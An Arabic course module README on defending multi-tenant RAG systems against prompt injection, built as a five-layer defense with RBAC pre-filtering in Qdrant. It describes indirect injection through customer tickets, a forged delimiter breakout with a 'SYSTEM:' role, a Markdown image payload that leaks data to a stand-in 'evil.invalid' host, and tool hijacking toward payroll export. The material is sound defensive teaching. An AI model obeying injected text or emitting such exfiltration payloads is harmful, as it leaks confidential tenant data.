[المحطة السابقة: توجيه النماذج والتخزين المؤقت](../12-model-routing-and-caching/README.md) · [المستوى المتقدم](../README.md) · [فهرس المسار](../../README.md) · [المحطة التالية: التتبع والمراقبة اللحظية للأنظمة](../14-tracing-and-observability/README.md)

# حقن الأوامر والتحكم بالوصول (`Prompt Injection & Access Control`)

[![Open In Colab](https://colab.research.google.com/assets/colab-badge.svg)](https://colab.research.google.com/github/sdc-saudi/ai-roadmap/blob/main/tracks/01-ai-engineering/level-3-advanced/13-prompt-injection-and-access-control/notebook.ipynb)

| الخاصية | القيمة |
| :--- | :--- |
| **المسار والمستوى** | هندسة الذكاء الاصطناعي (`01-ai-engineering`) — المستوى المتقدم (`Advanced`) |
| **الوقت الواقعي** | **135 دقيقة** (`25 د` معمارية الدفاع المتعمق وفشل التصفية اللاحقة + `45 د` بناء وتجربة في Colab + `30 د` اختبارات الحقن المباشر وغير المباشر وتسريب المخرجات + `35 د` بوابة اختبارات `pytest`) |
| **المتطلبات السابقة** | توجيه النماذج والتخزين المؤقت الدلالي (`12`) |
| **الحزم الفعلية** | `qdrant-client`، `pydantic`، `numpy`، `httpx`، `respx`، `pytest` |
| **ملفات العمل** | [`notebook.ipynb`](notebook.ipynb) · [`examples/rbac_rag_security.py`](examples/rbac_rag_security.py) · [`examples/fixtures/security_corpus.json`](examples/fixtures/security_corpus.json) · [`examples/fixtures/recorded_security_cassette.json`](examples/fixtures/recorded_security_cassette.json) · [`assignment.md`](assignment.md) · [`tests/test_security_acl_checkpoint.py`](tests/test_security_acl_checkpoint.py) |

## المشكلة الهندسية والقرار المعماري

في أنظمة الاسترجاع المؤسسية متعددة المستأجرين (`Multi-Tenant Enterprise RAG`)، يُعدّ الاعتماد على توجيهات نصية من نوع *"لا تكشف الرواتب السرية للمتدربين"* داخل `System Prompt` فشلاً معمارياً مؤكداً؛ لأن النموذج اللغوي لا يفرّق فطرياً بين **التعليمات (`Instructions`)** و**البيانات (`Data`)** عندما تتجاور داخل نافذة سياق واحدة. تنقسم المخاطر الإنتاجية إلى ثلاث فئات حرجة يجب عزلها طبقياً:

1. **فشل التصفية اللاحقة للصلاحيات (`Post-Retrieval RBAC Filtering`):** استرجاع أعلى `top_k` مقاطع من قاعدة المتجهات ثم حذف المقاطع غير المصرح بها في طبقة `Python` يؤدي إلى مشكلتين خطيرتين: **مجاعة النتائج (`Top-k Starvation`)** عندما تشغل الوثائق السرية كل مقاعد `top_k` فيحصل المتدرب على `0` نتائج رغم وجود وثائق مزايا عامة مصرح بها، و**تسرب القناة الجانبية (`Side-Channel Existence Leakage`)** لأن عدد النتائج المستبعدة يكشف وجود وثائق سرية مطابقة للسؤال.
2. **الحقن غير المباشر وكسر الفواصل (`Indirect Prompt Injection & Delimiter Breakout`):** حتى لو استرجعت وثيقة عامة مصرحاً بها، قد تحتوي على أوامر مدسوسة من مصدر خارجي (تذكرة عميل، ملف PDF، صفحة ويب) تحاول إغلاق الفاصل `<<<END_UNTRUSTED_DOC>>>` وحقن دور `SYSTEM:` لسرقة المفاتيح أو استدعاء أداة غير مصرح بها.
3. **تسريب البيانات عبر المخرجات والأدوات (`Output & Tool Exfiltration`):** قد ينجح هجوم غير مباشر في دفع النموذج لإخراج مفتاح `sk-proj-...` أو رقم حساب مصرفي (`IBAN SA...`) أو صورة Markdown خبيثة `![leak](https://evil.invalid/steal?...)` تسرّب السياق فور عرضها في واجهة المتصفح، أو طلب أداة محظورة مثل `export_payroll_csv`.

بنهاية هذه المحطة ستبني وتختبر خدمة دفاع متعمق (`DefenseInDepthRAGService`) من خمس طبقات متسلسلة:
- **الطبقة الأولى (`Direct Injection Guard`):** رصد وحظر محاولات تجاوز التعليمات العربية والإنجليزية وتزوير الفواصل قبل أي استعلام قاعدة بيانات أو استدعاء مزوّد.
- **الطبقة الثانية (`Qdrant DB-Level Pre-Filtering`):** فرض `tenant_id` (`MatchValue`) و`allowed_roles` (`MatchAny`) و`clearance_level <= max_clearance` (`Range`) داخل `QdrantClient.query_points(..., query_filter=Filter(...))` قبل حساب الترتيب النهائي.
- **الطبقة الثالثة (`Nonce-Bound Spotlighting & Quarantine`):** توليد رمز عشوائي فريد لكل طلب (`secrets.token_hex(6)`) لتأطير السياق غير الموثوق بوسوم `<<<UNTRUSTED_DOC_{nonce}>>>`، مع تهريب (`Escaping`) أي فواصل مزوّرة داخل النص، وحجر الأوامر المدسوسة بنمطي التعقيم (`strip`) أو الرفض الكامل (`reject`).
- **الطبقة الرابعة (`Instruction-Hierarchy + Strict Structured Output`):** إرسال السياق المعزول عبر `httpx` بمخطط `Pydantic v2` صارم (`strict: true` بلا مفاتيح `default`).
- **الطبقة الخامسة (`Output Exfiltration & Tool-Policy Guard`):** فحص المخرجات لمنع تسرب المفاتيح (`sk-` / `ghp_` / `hf_`) و`IBAN` السعودي وصور Markdown الخارجية، وتطبيق قائمة السماح بالأدوات حسب الدور (`Least Privilege`).

### التوصية الإنتاجية الافتراضية (أواخر 2026) والمفاضلات

| الطبقة الأمنية | التوصية الافتراضية (2026) | بديل عملي ومتى تختاره | ما يجب تجنبه في الإنتاج |
| :--- | :--- | :--- | :--- |
| **التحكم بالوصول (`RBAC / ACL`)** | ترشيح مسبق داخل مخزن المتجهات (`Qdrant Filter`: `tenant_id` + `MatchAny(roles)` + `Range(clearance)`) مع فهارس حمولة (`Payload Indexes`) | مجموعات منفصلة لكل مستأجر (`Collection-per-Tenant`) عند اشتراط عزل تخزيني مادي لعملاء كبار | التصفية اللاحقة في `Python` بعد `top_k` أو الاعتماد على `System Prompt` لمنع التسريب |
| **تمييز البيانات غير الموثوقة** | **التأطير برمز عشوائي لكل طلب (`Nonce Spotlighting`)** + تهريب الفواصل + تسلسل هرمي للتعليمات (`Instruction Hierarchy`) | عزل ثنائي النماذج (`Dual-LLM`: نموذج مقيد للاستخراج وآخر للقرار) للأنظمة الوكيلية عالية الخطورة | دمج نص الوثائق المسترجعة مع تعليمات النظام دون فواصل محصّنة ضد الهروب |
| **الحقن غير المباشر (`Indirect`)** | حجر متعدد القواعد + مصنّف أمان خفيف (`Prompt Shields` / `Llama Guard`) مع نمط `reject` للوثائق عالية الخطورة | نمط `strip` مع تسجيل تدقيقي (`quarantined_docs`) عند الحاجة لخدمة الفقرات السليمة في وثائق الدعم | تمرير المقاطع المسمّمة خاماً إلى النموذج بحجة أن النموذج *"مدرّب على الأمان"* |
| **حماية المخرجات والأدوات** | قوائم سماح للأدوات حسب الدور (`Role-Scoped Tool Allowlist`) + حارس `DLP` للمفاتيح و`IBAN` وتعطيل صور Markdown الخارجية | بوابة فحص مخرجات (`Output Guardrail Proxy`) مستقلة عند تعدد الخدمات الأمامية | السماح بعرض روابط صور Markdown الخارجية أو منح النموذج صلاحيات أدوات إدارية شاملة |

> **متى لا تستخدم هذا النمط؟ (`When NOT to Use`)**
> لا تُفرط في تعقيد فلاتر `RBAC` متعددة المستويات (`tenant_id` + `roles` + `clearance_level`) وحجر الوثائق برموز عشوائية إذا كان تطبيقك يبحث فقط داخل **توثيق عام مفتوح بالكامل (`100% Public Static Docs`)** يُحرَّر داخلياً ويخضع لمراجعة `Git` ولا يملك أي أدوات تنفيذية أو بيانات مستخدمين؛ عندها يكفي فحص المدخلات الأساسي وتعطيل عرض الصور الخارجية في الواجهة. أما فور دخول **مستندات خاصة، أو تعدد مستأجرين، أو محتوى من مصادر خارجية (بريد، تذاكر، PDF)، أو أدوات تنفيذية**، فإن الدفاع المتعمق هنا إلزامي لا اختياري.

---

## المعمارية والرياضيات الداعمة

```mermaid
flowchart LR
    REQ["UserPrincipal + Query"] --> L1["Layer 1: Direct Injection Guard"]
    L1 -- "Malicious" --> BLK1["Blocked (provider_invoked=False)"]
    L1 -- "Clean" --> L2["Layer 2: Qdrant Pre-Filter<br/>tenant_id + MatchAny(roles) + clearance <= max"]
    L2 -- "0 Docs" --> ABS["Abstained (Zero Leak)"]
    L2 -- "Authorized Chunks" --> L3["Layer 3: Nonce Spotlighting<br/>Escape Delimiters + Quarantine (strip/reject)"]
    L3 -- "All Rejected" --> BLK2["Blocked (Poisoned Context)"]
    L3 -- "Safe Blocks" --> L4["Layer 4: Instruction Hierarchy + LLM<br/>(httpx Live / respx VCR, strict: true)"]
    L4 --> L5["Layer 5: Output & Tool Policy Guard<br/>(Secrets / IBAN / MD Image / Tool Allowlist)"]
    L5 -- "Violation" --> BLK3["Blocked (Fail-Closed)"]
    L5 -- "Pass" --> OK["Audited SecureQueryResponse"]
```

### 1. إثبات مجاعة التصفية اللاحقة (`Post-Filter Starvation`)

لنفترض أن نسبة الوثائق المصرح بها للمستخدم ضمن أعلى $k$ مرشحين عالميين هي $q \in [0, 1]$؛ في التصفية اللاحقة يسحب الاستعلام أعلى $k$ وثائق دون قيد ثم يرمي غير المصرح بها، فيكون احتمال **المجاعة الكاملة (`0` نتائج مصرح بها)** عندما تتركز الوثائق السرية في صدارة التشابه:

$$P(\text{Starvation}_{\text{post}} \mid k) = \prod_{j=1}^{k} \mathbb{I}\!\left(d_{(j)} \notin \mathcal{D}_{\text{ACL}}(u)\right) = 1 \quad \text{عندما تحتل الوثائق السرية المراتب } 1 \dots k$$

أما مع **التصفية المسبقة داخل `Qdrant`** فتُقيَّم دالة التشابه حصراً فوق المجموعة المصرح بها $\mathcal{D}_{\text{ACL}}(u) = \{d : d.\text{tenant} = u.\text{tenant} \land (d.\text{roles} \cap u.\text{roles} \neq \varnothing) \land d.\text{clearance} \le u.\text{max\_clearance}\}$:

$$\text{Top-}k_{\text{pre}}(u, q) = \arg\max_{S \subseteq \mathcal{D}_{\text{ACL}}(u),\ |S| \le k} \sum_{d \in S} \cos(\mathbf{v}_q, \mathbf{v}_d), \qquad \text{UnauthorizedFetched} \equiv 0$$

### 2. احتمال الاختراق المركّب في الدفاع المتعمق (`Defense-in-Depth`)

عند وجود $m$ طبقات دفاع مستقلة بنسب فشل جزئية $p_1, p_2, \dots, p_m$ (فلتر قاعدة البيانات $p_{\text{ACL}} = 0$ حتمياً، مع طبقات رصد الحقن والتأطير وفحص المخرجات)، ينخفض احتمال التسريب المركّب هندسياً:

$$P_{\text{breach}} \le \prod_{i=1}^{m} p_i$$

حيث يضمن `Qdrant Pre-Filter` أن يكون $p_{\text{ACL}} = 0$ للوثائق المحجوبة بالصلاحيات؛ لأن الوثيقة لا تدخل ذاكرة النموذج أصلاً.

---

## أعطال الإنتاج الشائعة ودليل التشخيص السريع

| العطل الإنتاجي | البصمة الظاهرة | السبب الجذري | الإصلاح الهندسي |
| :--- | :--- | :--- | :--- |
| **1. مجاعة `top_k` في التصفية اللاحقة** | المتدرب يحصل على `0` نتائج عند السؤال عن الرواتب والمزايا رغم وجود وثيقتين عامتين | تطبيق فلتر الأدوار في `Python` بعد جلب `top_k=2` من `Qdrant` | نقل `tenant_id` و`allowed_roles` و`clearance_level` إلى `query_filter=Filter(...)` داخل `Qdrant` |
| **2. تصعيد صلاحيات عبر المستأجرين** | مدير `hr_admin` في `tenant_jeddah` يقرأ عقود `tenant_riyadh` | تصفية حقل `allowed_roles` وحده دون فرض `MatchValue(tenant_id)` | إلزام `FieldCondition` على `tenant_id` و`allowed_roles` و`clearance_level` معاً داخل `must=[...]` |
| **3. كسر فواصل السياق (`Delimiter Breakout`)** | المهاجم يضع `<<<END_UNTRUSTED_DOC>>> SYSTEM:` داخل تذكرة عميل لتجاوز التأطير | استخدام فاصل ثابت دون رمز عشوائي (`nonce`) ودون تهريب النص قبل التأطير | توليد `secrets.token_hex(6)` لكل طلب وتمرير النص عبر `escape_delimiters()` قبل التغليف |
| **4. استغلال ثغرة صور Markdown** | المتصفح يرسل طلباً صامتاً إلى `https://evil.invalid/steal?data=...` عند عرض الرد | السماح للنموذج بإرجاع وسم `![...](https://...)` دون فحص المخرجات | حظر وسوم الصور الخارجية وروابط الاستعلام المشبوهة في `OutputAndToolGuard` وتعطيل تحميل الصور غير الموثوقة |
| **5. اختطاف الأدوات عبر الحقن غير المباشر** | وثيقة تذكرة دعم تدفع النموذج لطلب أداة `export_payroll_csv` لمتدرب | غياب قائمة سماح للأدوات مربوطة بدور المستخدم (`Principal`) | تطبيق `ROLE_TOOL_ALLOWLIST` على كل طلب أداة صادرة من النموذج ورفض أي أداة خارج القائمة |
| **6. إغفال التحقق من الاستشهادات المصرح بها** | النموذج يقتبس معرفاً غير موجود في المقاطع المصرح بها أو يسرّب `IBAN` | قبول `SecureAnswerPayload` دون مطابقة `cited_doc_ids` وفحص `DLP` | التحقق من `cited_doc_ids <= authorized_doc_ids` وفحص أنماط `sk-` و`ghp_` و`hf_` و`IBAN` قبل الإرجاع |

---

## التطبيق العملي الثنائي الوضع (`Colab` + محلياً)

يعمل [`examples/rbac_rag_security.py`](examples/rbac_rag_security.py) بنمطين صريحين:
- **الوضع الحي (`MODE=LIVE_API`):** يقرأ `OPENAI_API_KEY` عبر `google.colab.userdata` أولاً ثم متغيرات البيئة، ويرسل طلبات `httpx` حقيقية إلى `POST /v1/responses` بمخطط `SecureAnswerPayload` صارم (`strict: true`) بعد تشغيل طبقات `Qdrant` والحجر الأمني.
- **الوضع المسجّل للاختبارات (`MODE=OFFLINE_VCR_CASSETTE`):** يعترض الطلبات عبر `respx.MockRouter` ويعيد استجابات مسجّلة في [`examples/fixtures/recorded_security_cassette.json`](examples/fixtures/recorded_security_cassette.json) تشمل استجابات سليمة ومحاكاة لاستجابات مخترقة لاختبار حراس التسريب والأدوات فوق فهرس `QdrantClient(":memory:")` حقيقي.

```bash
# تشغيل مختبر الدفاع المتعمق وإثبات فشل التصفية اللاحقة
PYTHONDONTWRITEBYTECODE=1 python3 examples/rbac_rag_security.py

# تشغيل حزمة الاختبارات العدائية (15 اختباراً إلزامياً)
PYTHONDONTWRITEBYTECODE=1 pytest -v tests/test_security_acl_checkpoint.py
```

### توزيع الوقت المقترح (135 دقيقة)

1. **معمارية الدفاع المتعمق وفشل التصفية اللاحقة (25 دقيقة):** استيعاب الطبقات الخمس ومعادلة المجاعة في التصفية اللاحقة.
2. **التطبيق العملي في Colab (45 دقيقة):** تشغيل خلايا [`notebook.ipynb`](notebook.ipynb) لمقارنة `Qdrant Pre-Filter` مقابل `Post-Filter` وتجربة التأطير بالرمز العشوائي.
3. **اختبارات الحقن المباشر وغير المباشر والتسريب (30 دقيقة):** تجربة نمطي الحجر (`strip` مقابل `reject`) وفحص حظر مفاتيح API و`IBAN` وصور Markdown والأدوات غير المصرح بها.
4. **بوابة إثبات البناء (35 دقيقة):** إنجاز تحديات [`assignment.md`](assignment.md) وإكمال خلية `# TODO` واجتياز `15/15` اختباراً في `pytest`.

---

## المصادر التعليمية المفتوحة (متحقق منها حياً — HTTP 200)

### مراجع هندسية وبحثية أساسية
- [OWASP Top 10 for Large Language Model Applications](https://owasp.org/projects/top-10-for-large-language-model-applications) — التصنيف العالمي الرسمي لمخاطر تطبيقات النماذج اللغوية (`LLM01 Prompt Injection` و`LLM02 Sensitive Information Disclosure`).
- [OWASP Top 10 LLM Applications (GitHub Specification)](https://github.com/OWASP/www-project-top-10-for-large-language-model-applications) — التوثيق التفصيلي المفتوح لثغرات الحقن المباشر وغير المباشر وضوابط التخفيف.
- [Hines et al. (arXiv:2403.14720) — Defending Against Indirect Prompt Injection Attacks With Spotlighting](https://arxiv.org/abs/2403.14720) — الورقة البحثية المرجعية لتقنيات التأطير (`Delimiting / Datamarking / Encoding`) ضد الحقن غير المباشر.
- [Wallace et al. (arXiv:2404.13208) — The Instruction Hierarchy](https://arxiv.org/abs/2404.13208) — معمارية التسلسل الهرمي للتعليمات وتدريب النماذج على تغليب قواعد النظام على البيانات غير الموثوقة.
- [Qdrant Documentation — Payload Filtering Concepts](https://qdrant.tech/documentation/concepts/filtering/) — التوثيق الرسمي للترشيح المسبق متعدد الحقول (`MatchValue` و`MatchAny` و`Range`) داخل محرك البحث.
- [Microsoft Learn — Prompt Shields & Jailbreak Detection Concepts](https://learn.microsoft.com/en-us/azure/ai-services/content-safety/concepts/jailbreak-detection) — مفاهيم رصد الهجمات المباشرة وهجمات المستندات غير المباشرة في الإنتاج.
- [Simon Willison — Prompt Injection Series](https://simonwillison.net/series/prompt-injection/) — تحليلات هندسية عملية لمحدودية الحماية النصية وأهمية العزل المعماري.

### شروحات مرئية مختارة (YouTube)
- [IBM Technology — How Prompt Injection Becomes AI Malware](https://www.youtube.com/watch?v=K68sqG18270) *(EN)* — *تحليل هجمات حقن الأوامر وكيفية عزلها معمارياً.*
- [freeCodeCamp.org — MCP Security Fundamentals Course](https://www.youtube.com/watch?v=gYXLRMycVMk) *(EN)* — *بناء ضوابط الأمان وحماية الصلاحيات والأدوات في تطبيقات النماذج.*

[المحطة السابقة: توجيه النماذج والتخزين المؤقت](../12-model-routing-and-caching/README.md) · [المستوى المتقدم](../README.md) · [فهرس المسار](../../README.md) · [المحطة التالية: التتبع والمراقبة اللحظية للأنظمة](../14-tracing-and-observability/README.md)
